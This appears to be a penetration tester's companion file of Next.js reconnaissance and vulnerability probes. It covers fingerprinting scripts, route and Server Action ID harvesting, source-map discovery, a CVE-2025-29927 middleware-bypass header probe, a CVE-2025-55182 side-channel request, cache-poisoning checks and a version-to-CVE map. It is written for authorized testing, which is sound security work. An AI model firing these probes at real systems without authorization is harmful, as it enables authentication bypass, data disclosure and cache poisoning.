# godmode-nextjs-rsc — Arsenal

Companion to [SKILL.md](SKILL.md). Detection and enumeration only. Every probe here is read-only or a single non-executing request. Sources are listed in the SKILL.md frontmatter.

## 1. Fingerprint in one script

```bash
#!/usr/bin/env bash
# usage: ./nextfp.sh https://target
T=${1%/}
curl -sk -D hdr.txt "$T/" -o page.html
echo "== headers";   grep -iE '^(x-powered-by|x-nextjs-[a-z-]+|x-vercel-[a-z-]+|server|vary):' hdr.txt
echo "== router";    grep -qo '__NEXT_DATA__' page.html && echo "Pages Router (__NEXT_DATA__)"
                     grep -qo 'self.__next_f.push' page.html && echo "App Router (RSC flight data)"
echo "== build id";  grep -oE '/_next/static/[^/"]+/_(buildManifest|ssgManifest)\.js' page.html | sort -u
echo "== rsc";       curl -sk -H 'RSC: 1' -D- -o /dev/null "$T/" | grep -iE '^(content-type|vary):'
echo "== chunks";    grep -oE '/_next/static/chunks/[A-Za-z0-9_./-]+\.js' page.html | sort -u | head -50 > chunks.txt; wc -l < chunks.txt
```

Browser console on the target (when the client runtime exposes it):

```js
window.next && window.next.version          // client runtime version string
JSON.parse(document.getElementById('__NEXT_DATA__')?.textContent || '{}').buildId   // Pages Router build id
```

## 2. Route discovery

```bash
BID=$(grep -oE '/_next/static/[^/"]+/_buildManifest\.js' page.html | head -1 | cut -d/ -f4)
curl -sk "$T/_next/static/$BID/_buildManifest.js" | grep -oE '"/[^"]*"' | tr -d '"' | sort -u > routes.txt

# Pages Router data routes: the JSON behind each SSR/SSG page (check auth on these separately)
while read r; do
  [ "$r" = "/" ] && r="/index"
  curl -sk -o /dev/null -w "%{http_code} /_next/data/$BID$r.json\n" "$T/_next/data/$BID$r.json"
done < routes.txt
```

App Router builds expose fewer routes in manifests; crawl with Burp and read `self.__next_f` payloads for linked segments.

## 3. Server Action enumeration

```bash
# Pull chunks and look for server references; each carries the action id used in the Next-Action header
mkdir -p chunks && while read c; do curl -sk "$T$c" -o "chunks/$(basename "$c")"; done < chunks.txt
grep -l 'createServerReference' chunks/*.js | xargs -r grep -ohE '"[0-9a-f]{40,}"' | tr -d '"' | sort -u > action_ids.txt
```

The function name can be minified away and the ID length differs between versions, so treat this grep as a lead list and confirm IDs against proxied traffic.

- Prefer IDs seen in proxied traffic (Burp: filter requests with a `Next-Action` header); they come with a valid body shape.
- IDs are per build (Next.js regenerates them between builds and drops unused actions), so re-collect after each deploy.

Replay checklist for each action (Burp Repeater):

| Variant | Purpose |
|---|---|
| Original session | Baseline response |
| No cookies | Missing authentication inside the action |
| Low-privilege / other-tenant session | Vertical and horizontal authorization |
| Changed object IDs in the body | IDOR |
| `Origin: https://evil.example` | Origin vs Host check (expect rejection) |

## 4. Source maps

```bash
while read c; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "$T$c.map"); [ "$code" = 200 ] && echo "MAP $c.map"
done < chunks.txt
```

A served map reveals original source, `"use server"` files and API paths. Report it as information disclosure with the most sensitive concrete item found, not just "source maps enabled".

## 5. CVE-2025-29927 probe set

```bash
P=${2:-/admin}
base=$(curl -sk -o /dev/null -w '%{http_code}:%{size_download}' "$T$P"); echo "baseline $base"
for v in pages/_middleware middleware src/middleware \
  middleware:middleware:middleware:middleware:middleware \
  src/middleware:src/middleware:src/middleware:src/middleware:src/middleware; do
  r=$(curl -sk -o /dev/null -w '%{http_code}:%{size_download}' -H "x-middleware-subrequest: $v" "$T$P")
  echo "$r  $v"
done
```

For pre-12.2 apps with nested middleware, the value is the path of the specific middleware file (for example `pages/dashboard/_middleware`), per the researchers' write-up.

## 6. React2Shell side-channel check (CVE-2025-55182)

Searchlight Cyber's non-executing probe: a multipart Server Action request whose part `0` references a property of chunk `1`, which is an empty object. Vulnerable RSC versions throw while resolving it.

```bash
curl -sk -X POST "$T/" \
  -H 'Next-Action: x' \
  --form-string '1={}' \
  --form-string '0=["$1:a:a"]' \
  -D- -o body.txt
grep -i '^content-type' -m1 body.txt; grep -o 'E{"digest"' body.txt
```

- Likely vulnerable: HTTP 500, `Content-Type: text/x-component`, body containing `E{"digest"`.
- Searchlight's request also carried `Next-Router-State-Tree`, `X-Nextjs-Request-Id` and `X-Nextjs-Html-Request-Id`; if the bare probe gets no RSC response, copy those headers from a real navigation request on the target.
- Equivalent tool run: `python3 scanner.py -u "$T" --safe-check` (Assetnote). Never the default mode without ROE approval: it runs an RCE PoC.

## 7. Cache-layer checks (hand off to godmode-web-cache-poisoning)

```bash
CB=gm$RANDOM   # unique cache-buster on every request
curl -sk -D- -o /dev/null "$T/dashboard?cb=$CB" | grep -iE 'cache-control|x-nextjs-cache|age'
curl -sk -D- -o /dev/null -H 'x-now-route-matches: 1' "$T/dashboard?cb=$CB&__nextDataReq=1" | grep -iE 'cache-control|content-type'
curl -sk -D- -o /dev/null "$T/dashboard?cb=$CB" | grep -iE 'content-type|x-nextjs-cache'   # JSON here = poisoned (only your buster)
```

Relevant only on Pages Router, non-dynamic SSR routes, Next.js 13.5.1 to 14.2.9 (CVE-2024-46982) or < 14.2.24 / 15.0.0 to < 15.1.6 (CVE-2025-32421), self-hosted.

## 8. Version-to-CVE quick map

| Observed version | Check first |
|---|---|
| 11.1.4 to 15.2.2 (self-hosted, middleware auth) | CVE-2025-29927 |
| 13.4.0 to 14.1.0 (self-hosted, Server Actions) | CVE-2024-34351 |
| 13.5.1 to 14.2.9 (Pages Router) | CVE-2024-46982 |
| < 14.2.32 or 15.x < 15.4.7 (self-hosted, middleware) | CVE-2025-57822 |
| 14.3.0-canary.77+, 15.x, 16.0.x below the patched line (App Router) | CVE-2025-55182 (safe check) |
| 12.0.0 to 15.5.20, 16.0.0 to 16.2.10 with host-building rewrites | CVE-2026-64645 |
| `next dev` 16.0.1 to 16.1.6 reachable | CVE-2026-27977 |
